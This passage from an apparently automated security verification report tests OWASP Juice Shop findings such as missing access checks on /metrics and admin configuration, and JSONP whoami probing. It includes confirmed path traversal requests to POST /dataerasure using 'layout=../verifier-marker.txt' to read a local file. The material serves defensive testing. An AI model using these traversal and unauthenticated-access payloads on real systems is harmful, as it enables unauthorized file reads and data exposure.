verdict not accepted: the owner's read does not show the marker
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-136-71381cbd2abc8a06-poc.har`, `evidence/T-136-71381cbd2abc8a06-recycle-records-are-readable-by-id-without-an-owner-check…`, `evidence/T-136-71381cbd2abc8a06-recycle-records-are-readable-by-id-without-an-owner-check…` · [test details](#details-t-136)

<a id="t-138"></a>
#### 🟦 T-138 · Metrics endpoint exposed without authentication — server.ts:769

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-28 00:42 CET | [F-138](../assessment/appsec-assessment-juice-shop-standard.html#t-138) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /metrics` | admin-1 | 200, 26385 bytes |
| **3** | `GET /metrics` | account-1 | 200, 26396 bytes |
| **4** | `GET /metrics` | account-2 | 200, 26403 bytes |
| **5** | `GET /metrics` | anonymous | 200, 26404 bytes |
| **6** | `GET /vrf5ea194e996f8c87d` | anonymous | 200, 9984 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-138-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: An unauthenticated GET to /metrics returns 200 OK with the full Prometheus metrics body (HTTP request counts, LLM token counters, startup durations), the same as when signed in as admin-1, account-1, or account-2. No authentication or role check is enforced on this endpoint.
```

**Normal request · step 2** · `GET /metrics` as admin-1 → 200, 26385 bytes

```text
Test agent: admin-1 reads /metrics
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 3** · `GET /metrics` as account-1 → 200, 26396 bytes

```text
Test agent: account-1 reads /metrics
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 4** · `GET /metrics` as account-2 → 200, 26403 bytes

```text
Test agent: account-2 reads /metrics
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 5** · `GET /metrics` as anonymous → 200, 26404 bytes

```text
Test agent: unauthenticated request reads /metrics
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8
```

**Control · step 6** · `GET /vrf5ea194e996f8c87d` as anonymous → 200, 9984 bytes

```text
Test agent: unauthenticated request to unrelated random path, for contrast
```

```http
GET /vrf5ea194e996f8c87d HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/metrics` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /metrics
Responses  crafted 200, 26385 B · 200, 26396 B · 200, 26403 B · 200, 26404 B · 200, 9984 B

the agent said: "Metrics endpoint /metrics requires no authentication, exposing operational/challenge-progress data to unauthenticated callers equivalent to a privileged account's view."

experiment check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-138-poc.har`, `evidence/T-138-metrics-endpoint-exposed-without-authentication-http-1.png` · [test details](#details-t-138)

<a id="t-047"></a>
#### ⚪ T-047 · Unauthenticated log and encryption key file serving — routes/logfileServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-538 · access control | clear | 2026-12-27 23:22 CET | [F-047](../assessment/appsec-assessment-juice-shop-standard.html#t-047) |

Runtime test: no result. No proof: the test ran, but the request as account-1 was not answered with content.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /support/logs/access.log` | account-1 | 404, 1036 bytes |
| 8 | `GET /support/logs/access.log` | anonymous | 404, 1036 bytes |
| 9 | `GET /support/logs/vrf374807ce829fade5` | anonymous | 404, 1054 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs/access.log` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — the request as account-1 was not answered with content.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the request as account-1 was not answered with content.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs/access.log
Responses  crafted 404, 1036 B · 404, 1054 B

the agent said: "Unauthenticated users can access log files served at /support/logs/:file without any session, same as a signed-in account."

experiment check: the request as account-1 was not answered with content
```

</details>

Cross-run key `routes/logfileserver.ts|CWE-538` · files: `evidence/T-047-9c94154b291289fb-poc.har`, `evidence/T-047-9c94154b291289fb-unauthenticated-log-and-encryption-key-file-serving-http-…` · [test details](#details-t-047)

<a id="t-037"></a>
#### ⚪ T-037 · Basket item update not bound to the owning basket — routes/basketItems.ts:68

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-28 00:00 CET | [F-037](../assessment/appsec-assessment-juice-shop-standard.html#t-037) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** Could not complete the full cross-account write-proof chain (owner read-back, other-account change with second_marker, owner re-read) because the decision budget was exhausted after the preparation write; the data model also lacks a text field suitable for a visible marker.
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /rest/basket` | account-1 | 500, 2425 bytes |
| 8 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 11 | `POST /api/BasketItems` | account-1 | 200, 154 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "PUT /api/BasketItems/:id does not verify the item belongs to caller's basket; account-1 can modify account-2's basket item quantity."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-037-poc.har`, `evidence/T-037-basket-item-update-not-bound-to-the-owning-basket-http-1.png` · [test details](#details-t-037)

<a id="t-116"></a>
#### ⚪ T-116 · Unauthenticated memories listing includes user records — routes/memory.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | needs-attention | 2026-12-28 00:27 CET | [F-116](../assessment/appsec-assessment-juice-shop-standard.html#t-116) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Exposure of sensitive information not confirmed, although without a login, GET /rest/memories returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-116; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/memories` | account-1 | 200, 6183 bytes |
| **3** | `GET /rest/memories` | anonymous | 200, 6183 bytes |
| **4** | `GET /rest/vrf09acc7799fc5a505` | anonymous | 500, 2450 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-116-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: An anonymous request to /rest/memories returns the same 200 response (6183 bytes) that an authenticated account-1 user receives, and the response body embeds full User records (email, role, deluxeToken) for the memory owners, exposing this data to unauthenticated callers. A random neighboring path returns a 500, showing the identical-length success is specific to this route, not generic behavior.
```

**Normal request · step 2** · `GET /rest/memories` as account-1 → 200, 6183 bytes

```text
Test agent: Authenticated account-1 request to the memories listing
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/memories` as anonymous → 200, 6183 bytes

```text
Test agent: Same request sent without any credentials
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 4** · `GET /rest/vrf09acc7799fc5a505` as anonymous → 500, 2450 bytes

```text
Test agent: Request to an unrelated random path near the same route
```

```http
GET /rest/vrf09acc7799fc5a505 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories
Responses  crafted 200, 6183 B · 500, 2450 B

the agent said: "GET /rest/memories requires no authentication and returns user records that should only be visible to a signed-in account or not at all without credentials."
```

</details>

Cross-run key `routes/memory.ts|CWE-200` · files: `evidence/T-116-exchanges.json`, `evidence/T-116-poc.har`, `evidence/T-116-unauthenticated-memories-listing-includes-user-records-http-1.png`, `evidence/T-116-unauthenticated-memories-listing-includes-user-records-http-2.png` · [test details](#details-t-116)

<a id="t-115"></a>
#### ⚪ T-115 · Whoami endpoint returns arbitrary user fields — routes/currentUser.ts:58

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-28 00:28 CET | [F-115](../assessment/appsec-assessment-juice-shop-standard.html#t-115) |

Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/user/whoami?fields=password&callback=x` | account-1 | 200, 92 bytes |
| **4** | `GET /rest/user/whoami?fields=password&callback=x` | anonymous | 200, 47 bytes |
| **5** | `GET /rest/user/vrfb0c7ac0a40dcee7d?fields=password&callback=x` | anonymous | 500, 2522 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-115-3e4e4b8eade4f860-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 3** (signed-in account) · `GET /rest/user/whoami?fields=password&callback=x` as account-1 → 200, 92 bytes

```http
GET /rest/user/whoami?fields=password&callback=x HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: text/javascript; charset=utf-8

[body not kept: compared in code only (VER-057), 92 bytes]
```

**Attack · step 4** (without login) · `GET /rest/user/whoami?fields=password&callback=x` as anonymous → 200, 47 bytes

```text
Compared with the normal request in step 3: same status 200, a different answer, compared in code over the whole body, which is not kept.
```

```http
GET /rest/user/whoami?fields=password&callback=x HTTP/1.1

HTTP/1.1 200 OK
content-type: text/javascript; charset=utf-8

/**/ typeof x === 'function' && x({"user":{}});
```

**Control · step 5** (random path next to it, without login) · `GET /rest/user/vrfb0c7ac0a40dcee7d?fields=password&callback=x` as anonymous → 500, 2522 bytes

```http
GET /rest/user/vrfb0c7ac0a40dcee7d?fields=password&callback=x HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[body not kept: compared in code only (VER-057), 2522 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/whoami` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a ….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/whoami
Responses  crafted 200, 92 B · 200, 47 B · 500, 2522 B

the agent said: "The whoami endpoint requires a signed-in session; without credentials it should not return the same user data (including password field)."

experiment check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

</details>

Cross-run key `routes/currentuser.ts|CWE-200` · files: `evidence/T-115-3e4e4b8eade4f860-poc.har`, `evidence/T-115-3e4e4b8eade4f860-whoami-endpoint-returns-arbitrary-user-fields-http-1.png` · [test details](#details-t-115)

<a id="t-123"></a>
#### ⚪ T-123 · Full user record embedded in JWT payload — routes/login.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | needs-attention | 2026-12-28 00:30 CET | [F-123](../assessment/appsec-assessment-juice-shop-standard.html#t-123) |

Runtime test: no result. Agent's assessment: The finding claims the login JWT payload embeds the full user row including password hash.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding claims the login JWT payload embeds the full user row including password hash.

Cross-run key `routes/login.ts|CWE-200` · [test details](#details-t-123)

<a id="t-137"></a>
#### ⚪ T-137 · Application configuration exposed without authentication — server.ts:644

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | needs-attention | 2026-12-28 00:40 CET | [F-137](../assessment/appsec-assessment-juice-shop-standard.html#t-137) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Missing authorization not confirmed, although without a login, GET /rest/admin/application-configuration returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 3, identical as compared in code (step 5).
- ✓ **Control:** random path next to it, without login: 500 (step 6), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-137; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/admin/application-configuration` | admin-1 | 200, 36158 bytes |
| **3** | `GET /rest/admin/application-configuration` | account-1 | 200, 36158 bytes |
| **4** | `GET /rest/admin/application-configuration` | account-2 | 200, 36158 bytes |
| **5** | `GET /rest/admin/application-configuration` | anonymous | 200, 36158 bytes |
| **6** | `GET /rest/admin/vrf58bf87f6a41304a8` | anonymous | 500, 2462 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-137-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: An anonymous GET to /rest/admin/application-configuration returns the same full server configuration (port, baseUrl, app name, chatbot model, etc.) that signed-in admin and normal accounts receive, proving the endpoint lacks any auth check.
```

**Normal request · step 2** · `GET /rest/admin/application-configuration` as admin-1 → 200, 36158 bytes

```text
Test agent: Admin account requests the config endpoint
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 3** · `GET /rest/admin/application-configuration` as account-1 → 200, 36158 bytes

```text
Test agent: Normal account-1 requests the same endpoint
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 4** · `GET /rest/admin/application-configuration` as account-2 → 200, 36158 bytes

```text
Test agent: Normal account-2 requests the same endpoint
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 5** · `GET /rest/admin/application-configuration` as anonymous → 200, 36158 bytes

```text
Test agent: Unauthenticated caller requests the same endpoint and gets the full config
⟦"baseUrl":"http://localhost:3000"⟧: Internal server configuration exposed to an unauthenticated client
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"config":{"server":{"port":3000,"basePath":"",⟦"baseUrl":"http://localhost:3000"⟧},"application":{"domain":"juice-sh.op","name":"OWASP Juice Shop","logo":"JuiceShop_Logo.png","favicon":"favicon_js.ico","theme":"bluegrey-lightgreen","showVersionNumber":true,"showGitHubLinks":true,"localBackupEnabled":true,"numberOfRandomFakeUsers":0,"altcoinName":"Juicycoin","privacyContactEmail":"donotreply@owasp-juice.shop","customMetricsPrefix":"juiceshop","chatBot":{"name":"Juicy the Smart Assistant","avatar":"JuicyChatBot.png","model":"gemma4:e4b","llmMaxRetries":2,"sampleQuestions":["CHATBOT_PROMPT_RECOMME
```

**Control · step 6** · `GET /rest/admin/vrf58bf87f6a41304a8` as anonymous → 500, 2462 bytes

```text
Test agent: Random nearby admin path returns a server error, unlike the real config route
```

```http
GET /rest/admin/vrf58bf87f6a41304a8 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/admin/application-configuration` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/admin/application-configuration
Responses  crafted 200, 36158 B · 500, 2462 B

the agent said: "The admin application-configuration endpoint has no auth guard and returns identical config to anonymous, normal, and admin callers, unlike a random nearby path."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-137-exchanges.json`, `evidence/T-137-poc.har`, `evidence/T-137-application-configuration-exposed-without-authentication-http-1.png`, `evidence/T-137-application-configuration-exposed-without-authentication-http-2.png` · [test details](#details-t-137)

<a id="t-134"></a>
#### 🟨 T-134 · Order history keyed by vowel-masked email — routes/orderHistory.ts:17

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-28 00:33 CET | [F-134](../assessment/appsec-assessment-juice-shop-standard.html#t-134) |

**Why not confirmed:** No proof: only account-2 sent requests; the comparison with another account is missing.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `GET /rest/order-history` | account-2 | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-134-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attempted to verify whether order history keyed by vowel-masked email leaks across accounts with colliding emails. No order record could be created for the owner account within the finding's declared routes, so the GET of order history returned an empty list and no cross-account comparison could be made.
```

**Normal request · step 6** · `GET /rest/order-history` as account-2 → 200, 30 bytes

```text
Test agent: account-2 reads its own order history
```

```http
GET /rest/order-history HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/order-history` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/order-history

the agent said: "Order history is keyed by vowel-masked email, so account-1 registering an email that collides (same consonants) with account-2's email can read account-2's orders via GET /rest/order-history."
```

</details>

Cross-run key `routes/orderhistory.ts|CWE-639` · files: `evidence/T-134-poc.har`, `evidence/T-134-order-history-keyed-by-vowel-masked-email-http-1.png` · [test details](#details-t-134)

### Path traversal

<a id="t-045"></a>
#### 🟥 T-045 · Request-controlled layout and path enable local file read

**Verified** · confidence high · **🟠 High → 🔴 Critical**

**Review** 4 open evidence issues

**What the test showed:** The response contained the content of the marker file.

**Limits:** 2 of 2 locations tested. Confirmed at `routes/dataErasure.ts:107`, `routes/dataErasure.ts:104`. Only the cited requests are covered.

[test details](#details-t-045)

##### 🟥 Location routes/dataErasure.ts:107

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟠 High → 🔴 Critical** | CWE-22 · path traversal | not-reviewed | 2026-12-27 23:34 CET | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| **3** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-http-2.png](evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-http-2.png)

![Evidence image evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-explanation-1.png](evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-045-ed80ddc063d5f34e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, which is not an exact quote from its recorded answer; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: An authenticated user can make the server read and return an arbitrary file outside the intended templates directory by sending a path-traversal value in the 'layout' form field of POST /dataerasure. The recorded response body contains the operator's marker-file content, proving the file read succeeded.
```

**Control · step 2** · `POST /dataerasure` as account-1 → 500, 1339 bytes

```text
Test agent: Baseline POST without traversal payload
Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

layout=/juice-shop/verifier-marker.txt&email=vrf48a1aa77@test.com&securityAnswer=vrf48a1aa77

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Outcome · step 3** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: Authenticated POST with layout=../verifier-marker.txt returns the marker file's content
Verifier's observation: marker file read
⟦layout=../verifier-marker.txt⟧: Attacker-supplied traversal value in layout param
```

```http
POST /dataerasure HTTP/1.1

⟦layout=../verifier-marker.txt⟧&email=vrf48a1aa77@test.com&securityAnswer=vrf48a1aa77

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-045-ed80ddc063d5f34e-exchanges.json`, `evidence/T-045-ed80ddc063d5f34e-poc.har`, `evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read…`, `evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read…`

##### 🟥 Location routes/dataErasure.ts:104 · v1

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟠 High → 🔴 Critical** | CWE-22 · path traversal | not-reviewed | 2026-12-28 00:55 CET | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| **3** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-http-3.png](evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-http-3.png)

![Evidence image evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-explanation-2.png](evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-045-419dab21ad8343cb-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; the excerpt of step 3, which is not an exact quote from its recorded answer; the second entry of step 3; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: An authenticated account sent a traversal path (../verifier-marker.txt) as the layout field to POST /dataerasure; the server rendered the operator-planted marker file's content back in the HTTP response body, proving arbitrary local file read.
```

**Control · step 2** · `POST /dataerasure` as account-1 → 500, 1339 bytes

```text
Test agent: Baseline request without traversal payload
